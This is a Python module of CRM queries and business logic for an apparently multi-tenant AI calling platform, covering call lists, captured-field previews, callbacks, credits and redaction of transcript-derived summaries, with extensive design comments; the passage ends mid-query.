"""CRM business logic AND queries — no repository layer (BACKEND-PATTERNS §1, §10).

Everything here runs on a session whose transaction already carries `app.tenant_id`,
so the isolation is RLS's job and no query in this file carries a `WHERE tenant_id`
belt for a belt-and-braces effect. That is deliberate: a `tenant_id` filter written by
hand is a filter that can be forgotten, and its presence would make it tempting to
trust the filter instead of the policy.
"""

from __future__ import annotations

import asyncio
import csv
import io
import re
from collections.abc import Collection, Mapping, Sequence
from dataclasses import dataclass
from datetime import UTC, datetime, timedelta
from typing import Any, Final, Literal, NamedTuple, get_args
from uuid import UUID

from pydantic import ValidationError
from sqlalchemy import text
from sqlalchemy.ext.asyncio import AsyncSession
from whyb_shared.calling_window import CALLING_HOURS_RULE, IST
from whyb_shared.cut_off import likely_cut_off_rows
from whyb_shared.events import SLOW_REPLY_MS, CallStatus
from whyb_shared.extraction import (
    MOMENT_KINDS,
    ExtractionField,
    OutcomeTag,
    corrected_moment_kind,
    goal_verdict,
    interest_moments_label,
    is_phone_field,
    next_step_owner,
    owner_step,
)
from whyb_shared.lead_fields import core_fields, with_core

from apps.api.agents import script_heal, speech_heal
from apps.api.agents.business_hours import count_after_hours_calls
from apps.api.agents.call_mistakes import (
    StoredTurn,
    agent_kind_calls,
    call_lookup_figures,
    call_rank,
)
from apps.api.agents.call_mistakes import call_mistakes as read_call_mistakes
from apps.api.agents.call_outcomes import outcome_lead_move
from apps.api.agents.languages import platform_default_language
from apps.api.billing.caps import read_spend_counters
from apps.api.billing.models import LEDGER_KEY_SINCE_SQL
from apps.api.callbacks.service import booked_by as callbacks_booked_by
from apps.api.callbacks.service import time_from as callbacks_time_from
from apps.api.campaigns.notes import account_fields, call_job
from apps.api.core.errors import ProblemError
from apps.api.core.settings import get_settings
from apps.api.core.spreadsheet_safety import disarm_for_csv
from apps.api.crm import columns as lead_column_registry
from apps.api.crm import export_words
from apps.api.crm.attention import block_remedy
from apps.api.crm.call_ending import read_ending
from apps.api.crm.captured import (
    captured_fields,
    holder_fields,
    unclear_fields,
    with_known_name,
    with_list_columns,
)
from apps.api.crm.lead_definition import BECAME_LEADS_SQL, REAL_CALL_SQL, stage_name
from apps.api.crm.lens import (
    CALL_AT,
    CallFilters,
    FieldFilters,
    LeadRowFilters,
    call_where,
    lead_row_clauses,
)
from apps.api.crm.live_calls import LIVE_STATE_SQL, RUNNING_SQL, live_state_params
from apps.api.crm.notes import OWNER_NOTE_KIND, note_bodies
from apps.api.crm.outcomes import normalise as normalise_outcome
from apps.api.crm.performance import IST_HOUR_SQL, IST_TODAY_SQL, IST_ZONE
from apps.api.crm.review_words import stored_field_said, summary_where
from apps.api.crm.schemas import (
    CallCallbackOut,
    CallDetailOut,
    CallFixScriptOut,
    CallGoalOut,
    CallHolderRefOut,
    CallMistakeOut,
    CallMomentOut,
    CallProgressStepOut,
    CallQualityOut,
    CallSignalOut,
    CallSummaryOut,
    CapturedChipOut,
    DashboardDayOut,
    DashboardOut,
    LeadOut,
    LeadStatus,
    LeadTimelineEventOut,
    LeadTimelineOut,
    SummaryState,
    TimelineNoteOut,
    TranscriptTurnOut,
    TurnTimingOut,
    insights_out,
)
from apps.api.crm.stage_labels import stage_labels
from apps.api.crm.step_progress import stored_progress
from apps.api.crm.turn_times import LineTime, TimedLine, line_times, stored_timeline
from apps.api.db.base import uuid7
from apps.api.db.like import contains_pattern, phone_suffix_pattern
from apps.api.db.result import rowcount_of
from apps.api.db.session import session_tenant
from apps.api.db.transition import transition_status
from apps.api.tenancy.business_copy import capabilities_for
from apps.api.tenancy.business_profile import BUSINESS_LANGUAGE_SQL
from apps.api.tenancy.core_labels import core_labels

# The SAME pass that produced `text_redacted` — see `redacted_summary`. Imported at
# module scope unlike `apps.workers.storage` in routes.py: `redaction` is pure regex
# with no third-party import behind it, so it costs nothing at cold start, and a lazy
# import of the function that enforces hard rule 5 is a function that is easy to
# forget to call.
from apps.workers.call_language import call_language
from apps.workers.caller_name import is_own_name
from apps.workers.extraction import MODEL_FAILURE
from apps.workers.moments import field_backed
from apps.workers.redaction import redact

MAX_PAGE = 200

# Read off the response model's own Literal rather than retyped here, so the six
# buckets the API promises and the six the DB CHECK constraint allows cannot drift
# apart in a way that silently drops a status from every client's tally.
LEAD_STATUSES: tuple[str, ...] = get_args(LeadStatus)

# The CSV export is the one read here with no page to bound it, and it materializes
# every row AND the whole file in the request. A tenant with 50k leads would turn one
# click into a hung worker, so the read is bounded and says so when it hits the bound —
# a silently truncated contact export is a worse failure than a refused one.
MAX_EXPORT_ROWS = 20_000

#: The rail's whole latency budget, in milliseconds. Researched number, and the one
#: `lead_facets` has always claimed to be inside; it is a ceiling on the SCREEN, not on
#: any one query, because a filter rail is a single thing to the person waiting for it.
FACET_RAIL_BUDGET_MS = 200

#: What one facet costs at the volume `list_leads` names as the point where a lead table
#: stops being small: **~50 ms** for a `GROUP BY` over 50,001 tenant leads, measured with
#: `EXPLAIN (ANALYZE, BUFFERS)` as the app role with RLS in the plan (PG 16.15). It is
#: the whole cost — a facet count must read every row in scope by definition, so there is
#: no index and no rewrite that makes one facet cheaper. Rounded UP from the 47.4-50.6 ms
#: measured band, because a budget divided by an optimistic cost is not a budget.
FACET_QUERY_COST_MS = 50

#: How many facets a panel may offer at once — DERIVED, not chosen (D-216).
#:
#: This was 8, on the research that 5-7 facets per results page is the point a filter
#: rail stops being scannable, "with room for a client whose capture list is genuinely
#: enum-heavy". That is a good argument about SCANNABILITY and it was the only argument
#: the number had: eight facets is eight sequential round trips, ~400 ms at six figures,
#: and `lead_facets`' own docstring promised the rail was "nowhere near" its 200 ms
#: budget. A ceiling nothing enforces is a promise, so the ceiling is now the budget
#: divided by what one facet costs, and widening either input moves it automatically.
#:
#: **The single-round-trip rewrite was written and measured before this was chosen, not
#: assumed away.** Both shapes were tried against the same 50,001-lead tenant: a
#: `CROSS JOIN unnest(keys)` with a per-facet `row_number()` window (209-221 ms, 12 MB
#: spilled to disk) and `GROUP BY GROUPING SETS ((1),(2),…,(8))` (223 ms). Both are ~2.8x
#: better than eight sequential queries and BOTH ARE STILL OVER THE BUDGET, because
#: PostgreSQL will not hash-aggregate either one: it has no `n_distinct` for
#: `data ->> 'key'` on a jsonb column whose key is bound at runtime, estimates every row
#: as its own group, and picks a sort. Forcing the hash shows the floor is 111 ms — real,
#: and unreachable without an `enable_sort = off` nobody should ship. So the rewrite buys
#: a 2.8x speedup, does not buy the budget, and costs the readability its rejection was
#: argued on. Bounding buys the budget outright.
#:
#: **What the client gets is a refusal they can act on, and it already exists**: the
#: first `MAX_FACET_FIELDS` facetable fields IN SCHEMA ORDER, plus
#: `FacetSet.omitted_field_count`, which the rail renders as "N more capture fields are
#: filterable but not shown here — ask us to reorder your capture list if you need one of
#: them". Reordering the extraction schema is the action, and it is one an operator can
#: take today. No shipped vertical template declares more than two enum fields, so this
#: bound is twice what anything on the platform uses.
MAX_FACET_FIELDS = FACET_RAIL_BUDGET_MS // FACET_QUERY_COST_MS

#: How many distinct values one facet may offer. Declared enum values are always shown;
#: this bounds the UNDECLARED ones a client's data can also contain (a schema edited
#: after rows were captured), which is otherwise unbounded.
MAX_FACET_VALUES = 50


def redacted_summary(value: str | None) -> str | None:
    """`calls.summary` through the SAME redaction pass that produced `text_redacted`.

    THE DEFECT. `summary` is written to the calls row unredacted
    (`workers/pipeline._persist_extraction`) and it is transcript-derived prose: the
    offline extractor's is a transcript line copied VERBATIM, and the model path is no
    safer, because the prompt asks for two sentences with nothing constraining what may
    appear inside them — which is exactly what `compliance/export.py` says about this
    column when it masks foreign numbers out of it before a subject access request
    ships. Returned raw by the list and the detail, it let a `staff` reader — the role
    DATA-MODEL §2 defines as "no raw transcripts" — read transcript content off the
    ordinary calls screen with no `calls:read_raw` check and no `audit_log` row. That is
    hard rule 5, and every other surface carrying this column already redacted it on the
    way out: the `call.completed` webhook, the hot-lead notification, the DPDP export.
    The screen the client actually looks at was the one that did not.

    THREE FIXES WERE AVAILABLE. This is the one that keeps the product.

    - *Gate the raw summary behind `calls:read_raw` + audit*, like the raw transcript.
      Correct for the artefact, wrong for the surface: staff are the people who work the
      calls queue, and a list of rows with an empty summary column is not a scannable
      list — it is a screen that has to be clicked through one call at a time. It would
      also read as a data loss to every client, for a column they see all day. Note that
      this option is not LOST: `get_call(raw=True)` returns the summary unredacted, so
      the audited raw-transcript route already IS the "see everything" path, and it is
      role-checked and audit-logged exactly as hard rule 5 requires.
    - *Stop the extractor producing verbatim summaries.* Necessary-looking and
      insufficient: it fixes neither the model path (free prose can quote a number the
      caller read out) nor the rows already stored — the breach is in data at rest, and
      a fix that only changes future extraction leaves every existing summary exposed
      behind a backfill migration. It would also change what the deterministic offline
      baseline emits, which is what the eval ratchet scores.
    - *Redact on the way out* — this one. The rule's own line is `text` vs
      `text_redacted`, and the redacted transcript is what a `calls:read` holder is
      already entitled to see. Putting the summary through the very same `redact()` call
      puts it on the permitted side of that exact line: the summary can now say no more
      than the redacted transcript it was derived from, and it stays a summary — prose,
      readable, scannable — because redaction is surgical about phone numbers, Aadhaar,
      PAN, cards, OTPs, emails and spoken digit runs, and leaves the sentence alone.

    It is a per-field judgement, not a blanket one, and the field beside it proves that:
    `LeadOut.data` is deliberately NOT redacted, because the client defined those
    extraction fields to capture this caller and masking them would delete the product.
    A summary is prose nobody specified; a captured field is prose somebody asked for.

    Cost, stated plainly: a caller who dictates a number now reads as
    `[phone ••23]` on the list. The owner who needs the digits has the audited route,
    and the lead's own number is on the row already.
    """
    if not value:
        return value
    return redact(value).text


# --- calls --------------------------------------------------------------------


#: Which calls (`crm/lens.py`, D-893): one definition for the log, its export and Pip.
_CALL_AT: Final = CALL_AT
_LIVE_STATE: Final = f"({LIVE_STATE_SQL})"
_RUNNING: Final = RUNNING_SQL


async def list_calls(
    session: AsyncSession,
    *,
    limit: int = 50,
    offset: int = 0,
    status: str | None = None,
    agent_id: UUID | None = None,
    filters: CallFilters | None = None,
    include_credits: bool = False,
    with_previews: bool = False,
) -> list[CallSummaryOut]:
    where, params = call_where(filters or CallFilters(status=status, agent_id=agent_id))
    page_size = min(limit, MAX_PAGE)
    params |= {"limit": page_size, "offset": offset, "window": page_size + offset}
    params |= live_state_params()
    narrowed = f"{where} AND" if where else "WHERE"

    credits_column = _CREDITS_USED_COLUMN if include_credits else "NULL"
    rows = (
        await session.execute(
            text(
                # The page is chosen from `calls` alone, then joined. Ordering the joined
                # rows instead ran the callback LATERAL and the lead-name subquery for every
                # call the account ever had before the sort kept 50 (132 ms at 60k calls).
                # Calls still running head the log (D-886), then newest first: the two
                # halves are separate branches so each is a plain `CALL_AT DESC` read the
                # running half answers from `ix_calls_tenant_created` (it is the last
                # `LIVE_LINE_HORIZON` of rows) and the rest can be read in index order.
                "WITH page AS (SELECT p.id, p.live FROM ("
                f"(SELECT c.id, true AS live, {_CALL_AT} AS call_at FROM calls c "
                f"{narrowed} {_RUNNING} ORDER BY call_at DESC, c.id DESC LIMIT :window) "
                "UNION ALL "
                f"(SELECT c.id, false AS live, {_CALL_AT} AS call_at FROM calls c "
                f"{narrowed} NOT ({_RUNNING}) ORDER BY call_at DESC, c.id DESC LIMIT :window)"
                ") p ORDER BY p.live DESC, p.call_at DESC, p.id DESC "
                "LIMIT :limit OFFSET :offset) "
                "SELECT c.id, c.agent_id, a.name, c.direction, c.status, "
                f"{_INBOUND_CALLER_COLUMN}, "
                "c.to_e164, c.started_at, c.duration_s, c.outcome_tag, c.sentiment, "
                "c.summary, c.lead_id, c.summary_state, c.headline, "
                "(c.trial_call OR c.paid_test_call), "
                f"{_CALLBACK_COLUMNS}, {_LEAD_NAME_COLUMN}, {credits_column}, "
                "c.business_outcome, c.business_outcome_label, c.follow_up_state, c.created_at, "
                f"a.business_outcomes, {_LIVE_STATE} AS live_state, {_BUSINESS_NAME_COLUMN}, "
                f"cb.source_execution_id, cb.next_attempt_at, {_HOLDER_COLUMNS} "
                "FROM page JOIN calls c ON c.id = page.id JOIN agents a ON a.id = c.agent_id "
                f"{_CALLBACK_JOIN} {_HOLDER_JOIN} "
                f"ORDER BY page.live DESC, {_CALL_AT} DESC, c.id DESC"
            ),
            params,
        )
    ).all()
    previews = (
        await captured_previews(
            session, agent_of_call={UUID(str(r[0])): UUID(str(r[1])) for r in rows}
        )
        if with_previews
        else {}
    )
    return [
        CallSummaryOut(
            id=r[0],
            agent_id=r[1],
            agent_name=r[2],
            direction=r[3],
            status=r[4],
            caller_e164=r[5] if r[3] == "inbound" else r[6],
            started_at=r[7],
            duration_s=r[8],
            outcome_tag=normalise_outcome(r[9]),
            sentiment=r[10],
            # There is no raw variant of the LIST — no route, no permission, no audit
            # row — so this one is redacted unconditionally.
            # The list loads no step reading, so an earlier release's quoted-step sentence
            # is dropped here rather than rebuilt; the call page rebuilds it.
            summary=redacted_summary(summary_where(_shown_summary(r[11], r[13]), None)),
            lead_id=r[12],
            summary_state=_summary_state(r[11], r[13]),
            headline=r[14],
            test_call=bool(r[15]),
            callback=_callback_out(r[16:21], key=r[30], next_try=r[31]),
            lead_name=_caller_name(r[21], agent_name=r[2], business_name=r[29]),
            credits_used_inr=f"{r[22]:.2f}" if r[22] is not None and r[22] > 0 else None,
            captured_preview=previews.get(r[0], []),
            campaign=_holder_ref(r[32], r[33]),
            inbound_line=_holder_ref(r[34], r[35]),
            business_outcome=r[23],
            business_outcome_label=r[24],
            business_outcome_lead_status=outcome_lead_move(r[27], r[23]),
            follow_up_state=r[25],
            created_at=r[26],
            live_state=r[28],
        )
        for r in rows
    ]


#: What the call took from the balance: its `usage` debit, keyed by the call id
#: (`billing/service.charge_for_call`), read through `ux_credit_ledger_tenant_reason_ref`.
#: That index is partial on its cutoff (`LEDGER_KEY_SINCE_SQL`), so the lookup must repeat
#: the bound or the planner reads every ledger row of the tenant once per call on the page
#: (4.5 ms a row at 24k debits). A call created on or after the cutoff has its debit after it
#: too (`record_entry` stamps `clock_timestamp()` after the call row exists); an older call
#: keeps the unbounded read.
_LEDGER_KEY_SINCE: Final = LEDGER_KEY_SINCE_SQL
_CREDITS_USED_COLUMN = (
    f"(CASE WHEN c.created_at >= {_LEDGER_KEY_SINCE} THEN "
    "(SELECT -sum(l.delta) FROM credit_ledger l WHERE l.tenant_id = c.tenant_id "
    "AND l.reason = 'usage' AND l.ref = c.id::text AND l.delta < 0 "
    f"AND l.occurred_at >= {_LEDGER_KEY_SINCE}) "
    "ELSE (SELECT -sum(l.delta) FROM credit_ledger l WHERE l.tenant_id = c.tenant_id "
    "AND l.reason = 'usage' AND l.ref = c.id::text AND l.delta < 0) END) AS credits_used"
)

#: How many details a call row shows, and how long each value may run before it is cut.
PREVIEW_CHIPS: Final = 3
PREVIEW_VALUE_CHARS: Final = 40


def _chip_value(value: Any) -> str | None:
    if value is None or isinstance(value, dict):
        return None
    if isinstance(value, bool):
        return "Yes" if value else "No"
    if isinstance(value, list):
        value = ", ".join(str(v) for v in value if v not in (None, ""))
    shown = " ".join(str(value).split())
    if not shown:
        return None
    if len(shown) > PREVIEW_VALUE_CHARS:
        shown = shown[: PREVIEW_VALUE_CHARS - 1].rstrip() + "…"
    return shown


async def captured_previews(
    session: AsyncSession, *, agent_of_call: dict[UUID, UUID]
) -> dict[UUID, list[CapturedChipOut]]:
    """The first few details each call captured, in its holder's field order: the call's
    campaign's or line's own list when it has one (`captured.holder_fields`), else its
    agent's.

    Three reads for the whole page rather than `captured_fields` per row: the newest
    extraction of each call, the holders' lists, and every schema version of the agents on
    the page. A label
    comes from the newest version that knows the key (core fields first), so a renamed
    field keeps a name; phone-type fields are skipped (`CallSummaryOut.captured_preview`).
    """
    if not agent_of_call:
        return {}
    extractions = (
        await session.execute(
            text(
                "SELECT DISTINCT ON (call_id) call_id, data FROM call_extractions "
                "WHERE call_id = ANY(:ids) ORDER BY call_id, created_at DESC"
            ),
            {"ids": list(agent_of_call)},
        )
    ).all()
    if not extractions:
        return {}
    schema_rows = (
        await session.execute(
            text(
                "SELECT agent_id, fields FROM extraction_schemas "
                "WHERE agent_id = ANY(:aids) ORDER BY agent_id, version DESC"
            ),
            {"aids": list(set(agent_of_call.values()))},
        )
    ).all()
    named = await core_labels(session)
    fields_by_agent: dict[UUID, list[ExtractionField]] = {}
    for agent_id, fields in schema_rows:
        known = fields_by_agent.setdefault(UUID(str(agent_id)), [])
        seen = {f.key for f in known}
        for field in with_core(fields or [], named):
            if field.key not in seen:
                known.append(field)
                seen.add(field.key)
    held = await holder_fields(session, [UUID(str(r[0])) for r in extractions])
    out: dict[UUID, list[CapturedChipOut]] = {}
    for call_id, data in extractions:
        cid = UUID(str(call_id))
        if not isinstance(data, dict):
            continue
        holder = held.get(cid)
        fields = (
            with_core(holder, named)
            if holder
            else fields_by_agent.get(agent_of_call[cid]) or with_core([], named)
        )
        chips: list[CapturedChipOut] = []
        for field in fields:
            if len(chips) == PREVIEW_CHIPS:
                break
            # The name is already the row's title; a phone number is not chip material.
            if field.key == "name" or is_phone_field(field):
                continue
            shown = _chip_value(data.get(field.key))
            if shown is not None:
                chips.append(CapturedChipOut(label=field.label, value=shown))
        if chips:
            out[cid] = chips
    return out


#: The newest call back booked ON a call, beside the call (F-4/F-5). LATERAL so it is one
#: index read per row (`ix_scheduled_callbacks_source_call`), and the newest by
#: `booked_at` because a conversation keeps one live promise and that is the one it holds.
_CALLBACK_JOIN = (
    "LEFT JOIN LATERAL (SELECT s.id, s.requested_at, s.status, s.last_refusal_reason, "
    "s.last_refusal_rule, s.source_execution_id, s.next_attempt_at "
    "FROM scheduled_callbacks s WHERE s.source_call_id = c.id "
    "AND s.tenant_id = c.tenant_id ORDER BY s.booked_at DESC, s.id DESC LIMIT 1) cb ON true"
)
_CALLBACK_COLUMNS = (
    "cb.id, cb.requested_at, cb.status, cb.last_refusal_reason, cb.last_refusal_rule"
)
#: The campaign that placed the call and the inbound line that took it, by name (D-1006).
#: Joined on their primary keys in the same statement as the page, so a page of calls costs
#: no read per row; an archived holder still joins and keeps its name.
_HOLDER_JOIN = (
    "LEFT JOIN campaigns hc ON hc.id = c.campaign_id "
    "LEFT JOIN inbound_lines hl ON hl.id = c.inbound_line_id"
)
_HOLDER_COLUMNS = "hc.id, hc.name, hl.id, hl.name"


def _holder_ref(holder_id: Any, name: Any) -> CallHolderRefOut | None:
    return None if holder_id is None else CallHolderRefOut(id=holder_id, name=str(name))


CallFixState = Literal["repaired", "repairing", "agent_repaired"]


async def _agent_fixes(
    session: AsyncSession, call_id: UUID, started_at: datetime | None, kinds: list[str]
) -> dict[str, CallFixState]:
    """`agent_repaired` for each speech habit of `kinds` the agent's block in force has
    covered since this call started (D-1089, `agents/speech_heal`)."""
    wanted = [k for k in kinds if k in speech_heal.HABIT_KINDS]
    if not wanted or started_at is None:
        return {}
    agent_id = (
        await session.execute(text("SELECT agent_id FROM calls WHERE id = :c"), {"c": call_id})
    ).scalar_one_or_none()
    if agent_id is None:
        return {}
    heals = await speech_heal.heals_of(session, agent_id, since=started_at)
    out: dict[str, CallFixState] = {}
    for kind in wanted:
        heal = speech_heal.heal_for_kind(heals, kind)
        if heal is not None and heal.state != "rolled_back" and heal.applied_at >= started_at:
            out[kind] = "agent_repaired"
    return out


async def _call_mistakes_out(
    session: AsyncSession,
    call_id: UUID,
    *,
    agent_id: UUID,
    campaign_id: UUID | None,
    inbound_line_id: UUID | None,
    started_at: datetime | None,
) -> tuple[list[CallMistakeOut], CallFixScriptOut | None]:
    """The call's mistakes, most worth the owner's attention first (`call_mistakes.call_rank`),
    each with what was done since: the script it was spoken from repaired of it, being
    repaired, still causing it (the owner can have it fixed there), or else with our team
    (`script_heal.call_fix_states`, `script_heal.still_in_script`); and that script.

    The script is the one `mistake_fixes.holder_of_latest_call` repairs: the line's when the
    call rang through a line (a campaign's call-back placed through a line carries both), else
    its campaign's, a campaign's Test call included, which `calls.campaign_id` leaves out."""
    mistakes = await read_call_mistakes(session, call_id)
    if not mistakes:
        return [], None
    if inbound_line_id is not None:
        campaign_id = None
    elif campaign_id is None:
        found = await call_job(session, call_id)
        campaign_id = found[1] if found is not None and found[0] == "campaign" else None
    kinds = [m.kind for m in mistakes]
    fixes: dict[str, str] = dict(
        await script_heal.call_fix_states(
            session,
            campaign_id=campaign_id,
            inbound_line_id=inbound_line_id,
            call_started_at=started_at,
            kinds=kinds,
        )
    )
    holder: CallFixScriptOut | None = None
    if campaign_id is not None or inbound_line_id is not None:
        heal_kind: script_heal.HolderKind = "line" if inbound_line_id is not None else "campaign"
        holder_id = inbound_line_id or campaign_id
        assert holder_id is not None
        name = (
            await session.execute(
                text(
                    "SELECT name FROM inbound_lines WHERE id = :h"
                    if heal_kind == "line"
                    else "SELECT name FROM campaigns WHERE id = :h"
                ),
                {"h": holder_id},
            )
        ).scalar()
        if name is not None:
            holder = CallFixScriptOut(
                kind="inbound_line" if heal_kind == "line" else "campaign",
                id=holder_id,
                name=str(name),
            )
            for kind in await script_heal.still_in_script(
                session,
                kind=heal_kind,
                holder_id=holder_id,
                agent_id=agent_id,
                kinds=[k for k in kinds if k not in fixes],
            ):
                fixes[kind] = "in_script"
    fixes.update(
        await _agent_fixes(session, call_id, started_at, [k for k in kinds if k not in fixes])
    )
    calls = await agent_kind_calls(session, call_id, kinds)
    ranked = sorted(
        mistakes,
        key=lambda m: call_rank(
            m.kind,
            owner_fixes=fixes.get(m.kind) == "in_script",
            calls=calls.get(m.kind, 0),
            turn_idx=m.turn_idx,
        ),
    )
    return [
        CallMistakeOut(
            kind=m.kind,
            label=m.label,
            instead=m.instead,
            turn_idx=m.turn_idx,
            fix=fixes.get(m.kind, "told"),  # type: ignore[arg-type]
        )
        for m in ranked
    ], holder


#: Who called in. A forwarded call that showed the business's own number (D-746) names its
#: caller only through its lead, which is filed under the call-back number they gave.
_INBOUND_CALLER_COLUMN = (
    "CASE WHEN c.caller_id_hidden THEN (SELECT hl.phone_e164 FROM leads hl "
    "WHERE hl.id = c.lead_id AND hl.deleted_at IS NULL) ELSE c.from_e164 END AS inbound_caller"
)
#: The name on the call's lead, so a call row can say who rather than only a number. A
#: scalar subquery rather than a join, for the reason `_LEAD_COLUMNS` gives.
_LEAD_NAME_COLUMN = (
    "(SELECT ln.name FROM leads ln WHERE ln.id = c.lead_id AND ln.deleted_at IS NULL) AS lead_name"
)
#: The name on the campaign list row this call dialled (a call-back of a campaign call
#: carries the campaign too, D-914), matched on the number like `contact_details.call_origin`.
_LIST_NAME_COLUMN = (
    "(SELECT cc.name FROM campaign_contacts cc WHERE cc.campaign_id = c.campaign_id "
    "AND cc.phone_e164 = CASE WHEN c.direction = 'outbound' THEN c.to_e164 ELSE c.from_e164 END "
    "AND cc.name IS NOT NULL LIMIT 1) AS list_name"
)
#: The same row's own columns (`campaign_contacts.custom`), one row per number per campaign.
_LIST_COLUMNS_COLUMN = (
    "(SELECT cc.custom FROM campaign_contacts cc WHERE cc.campaign_id = c.campaign_id "
    "AND cc.phone_e164 = CASE WHEN c.direction = 'outbound' THEN c.to_e164 ELSE c.from_e164 END "
    "LIMIT 1) AS list_columns"
)
#: The business's own name, which `_caller_name` keeps off the caller's side of a call.
_BUSINESS_NAME_COLUMN = (
    "(SELECT o.name FROM organizations o WHERE o.id = c.tenant_id) AS business_name"
)


def _caller_name(
    lead_name: str | None, *, agent_name: str | None, business_name: str | None
) -> str | None:
    """The lead's name as the caller on this call, or None when it is the call's own agent's
    name or the business's. Leads renamed to the agent before the pipeline stopped doing it
    (`caller_name.py`) are repaired by migration c5e2a9d4f713; this keeps any that a lead
    source or an import still carries from labelling the caller's lines as the agent.

    The lead itself keeps the name and the Leads screen shows it: there the owner may have
    set it on purpose, while on a call it is the agent's own name standing in the caller's
    place."""
    if is_own_name(lead_name, agent_name=agent_name, business_name=business_name):
        return None
    return lead_name


def _shown_summary(summary: str | None, state: str | None) -> str | None:
    """The stored English summary, unless the pipeline marked it `empty`: the state a
    transcript line stored as a summary before 10 Oct 2026 was given (migration
    c4e8a1f7d290), which the call list must not show as one (F-6)."""
    return None if state == "empty" else summary


def _summary_state(summary: str | None, state: str | None) -> SummaryState:
    """`ready` whenever a summary is shown, whatever wrote it; otherwise the stored state."""
    if _shown_summary(summary, state) or state == "ready":
        return "ready"
    if state == "failed":
        return "failed"
    if state == "empty":
        return "empty"
    return "pending"


#: The owner's sentence for a call-back waiting on the calling hours. The gate's own sentence
#: states the rule ("only placed between 9:00 and 21:00 IST") without saying what happens to
#: this call-back; `next_try_at` beside this says when it goes out.
CALLBACK_WAITS_FOR_HOURS: Final = (
    "Calling hours had closed, so it waits until they open again (9 am to 9 pm)."
)


def _callback_out(
    cells: Any, *, key: str | None, next_try: datetime | None
) -> CallCallbackOut | None:
    callback_id, due_at, status, reason, rule = cells
    if callback_id is None:
        return None
    waiting = status == "scheduled"
    return CallCallbackOut(
        id=callback_id,
        due_at=due_at,
        status=status,
        blocked_reason=CALLBACK_WAITS_FOR_HOURS if rule == CALLING_HOURS_RULE else reason,
        blocked_rule=rule,
        booked_by=callbacks_booked_by(key),
        time_from=callbacks_time_from(key),
        next_try_at=(max(due_at, next_try) if next_try is not None else due_at)
        if waiting
        else None,
    )


#: The owner's sentence for each `calls.not_placed_reason` (D-842). Our wording, never the
#: voice platform's, whose reason can name a number (hard rule 6).
NOT_PLACED_WORDS: Final[dict[str, str]] = {
    "from_number_withdrawn": (
        "This call was waiting to be placed from a number that was then given to another "
        "agent, so it was not made."
    ),
    "unstated": "This call was waiting to be placed and could not be made.",
    "lines_full": "Not placed: all your call lines were busy, so nobody was rung.",
    "dial_lost": "This call did not go through, so nobody was rung.",
    "refused": "This call could not be started, so nobody was rung.",
}


#: Added to the busy-lines sentence on a campaign's own call, which is dialled again.
LINES_FULL_CAMPAIGN_WORDS: Final = " The campaign tries again when a line is free."


def _not_placed_words(reason: str | None, *, campaign: bool) -> str | None:
    words = NOT_PLACED_WORDS.get(reason or "")
    if words is not None and reason == "lines_full" and campaign:
        return words + LINES_FULL_CAMPAIGN_WORDS
    return words


def _timeline_out(value: object) -> list[TurnTimingOut] | None:
    """A stored `calls.engine_timeline` for the operator's view."""
    timeline = stored_timeline(value)
    if timeline is None:
        return None
    turns = timeline.turns
    return [
        TurnTimingOut.model_validate(t.model_dump(exclude={"caller_stopped_at_ms"})) for t in turns
    ]


async def _with_lookups(
    session: AsyncSession,
    quality: CallQualityOut,
    *,
    call_id: UUID,
    agent_id: UUID,
    turns: list[StoredTurn],
    unheard: frozenset[int],
) -> CallQualityOut:
    """`quality` with the replies that needed a lookup and how many had one, worked out now
    from the transcript, so a call from before the measure shows it too."""
    if not turns:
        return quality
    figures = await call_lookup_figures(
        session, call_id=call_id, agent_id=agent_id, turns=turns, unheard=unheard
    )
    return quality.model_copy(
        update={
            "lookups_needed": figures.needed,
            "lookups_needed_done_min": figures.looked_up_min,
            "lookups_needed_done_max": figures.looked_up_max,
        }
    )


def _signals_out(stored: Sequence[Any], quality: object) -> list[CallSignalOut]:
    """What was reported about the call, with the slow reply read from its own figures: no engine
    we run says so while a call is on."""
    out = [CallSignalOut(kind=s[0], occurred_at=s[1]) for s in stored]
    figures = quality if isinstance(quality, dict) else {}
    longest = max(figures.get("answer_ms_max") or 0, figures.get("reply_ms_max") or 0)
    if longest > SLOW_REPLY_MS and all(signal.kind != "slow_reply" for signal in out):
        out.append(CallSignalOut(kind="slow_reply", occurred_at=None))
    return out


async def get_call(
    session: AsyncSession, call_id: UUID, *, raw: bool = False, operator: bool = False
) -> CallDetailOut:
    """`raw=True` returns unredacted transcript text AND the unredacted summary. The
    CALLER is responsible for the role check and the audit_log write — this function
    does not decide policy, it just stops the default path from ever reaching the raw
    column.

    `summary` moves with the transcript rather than having a switch of its own: it is
    derived from the transcript (`redacted_summary` states the reasoning), so a reader
    entitled to one is entitled to the other, and a reader entitled to neither must not
    be handed one of them through the back door.

    `operator=True` (an operator in a view-as session) adds the per-turn timeline (D-902),
    which is an operator's tuning view and is never sent to a client.
    """
    row = (
        await session.execute(
            text(
                "SELECT c.id, c.agent_id, a.name, c.direction, c.status, "
                f"{_INBOUND_CALLER_COLUMN}, "
                "c.to_e164, c.started_at, c.duration_s, c.outcome_tag, c.sentiment, "
                "c.summary, c.lead_id, c.recording_url, c.disclosure_played, "
                "c.summary_state, c.headline, (c.trial_call OR c.paid_test_call), "
                f"{_CALLBACK_COLUMNS}, "
                "c.summary_local, c.summary_language, c.summary_source, c.next_step, "
                "c.callback_requested, c.translation_state, "
                f"{_LEAD_NAME_COLUMN}, COALESCE(a.language_primary, {BUSINESS_LANGUAGE_SQL}), "
                "c.engine_quality, c.engine_call_id, "
                "c.caller_id_hidden, c.forwarding_test_id IS NOT NULL, c.forwarded_to_phone, "
                "c.business_outcome, c.business_outcome_label, c.not_placed_reason, "
                "c.follow_up_state, a.business_outcomes, c.engine_timeline, c.insights, "
                f"{_BUSINESS_NAME_COLUMN}, "
                "cb.source_execution_id, cb.next_attempt_at, "
                "c.next_step_by, c.goal_reason, c.goal_reached, "
                "(SELECT g.goal FROM campaigns g WHERE g.id = c.campaign_id), "
                f"{_LIST_NAME_COLUMN}, c.tenant_id, {_HOLDER_COLUMNS}, {_LIST_COLUMNS_COLUMN}, "
                "c.campaign_id IS NOT NULL "
                f"FROM calls c JOIN agents a ON a.id = c.agent_id {_CALLBACK_JOIN} "
                f"{_HOLDER_JOIN} "
                "WHERE c.id = :cid"
            ),
            {"cid": call_id},
        )
    ).first()
    if row is None:
        raise ProblemError.not_found("Call")

    column = "text" if raw else "text_redacted"
    turns = (
        await session.execute(
            text(
                f"SELECT idx, speaker, COALESCE({column}, ''), lang, start_ms, text_en, "
                "start_approximate, char_length(text), COALESCE(text, '') "
